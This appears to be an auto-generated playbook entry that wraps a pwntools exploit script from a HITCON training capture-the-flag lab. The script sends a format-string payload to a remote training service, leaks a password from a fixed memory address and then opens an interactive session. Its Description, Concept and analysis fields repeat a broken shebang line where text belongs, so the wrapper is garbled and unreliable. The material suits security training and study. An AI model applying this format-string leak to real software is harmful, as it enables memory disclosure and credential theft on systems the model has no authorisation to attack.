# crack

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-12FAD40727C1C08A`
> Repository: bash-c/HITCON-Training-Writeup
> Original path: LAB/lab7/crack.py
> Source: https://github.com/bash-c/HITCON-Training-Writeup/blob/8a3e329d2f8a5ad1e0947a80bdde90d79e71d873/LAB/lab7/crack.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*-

## Concept

!/usr/bin/env python -*- coding: utf-8 -*-

## Objective

Use the documented crack script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- crack
- miscellaneous
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: crack

Run the documented crack script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

host = "training.pwnable.tw"
port = 11007

r = remote(host,port)

password_addr = 0x804a048
r.recvuntil("?")

r.sendline(p32(password_addr) + "#" + "%10$s" + "#" )
r.recvuntil("#")
p = r.recvuntil("#")
password = <REDACTED_SECRET>
r.recvuntil(":")
r.sendline(str(password))
r.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `bash-c/HITCON-Training-Writeup`
- Path: `LAB/lab7/crack.py`
- Commit: `8a3e329d2f8a5ad1e0947a80bdde90d79e71d873`
- URL: https://github.com/bash-c/HITCON-Training-Writeup/blob/8a3e329d2f8a5ad1e0947a80bdde90d79e71d873/LAB/lab7/crack.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
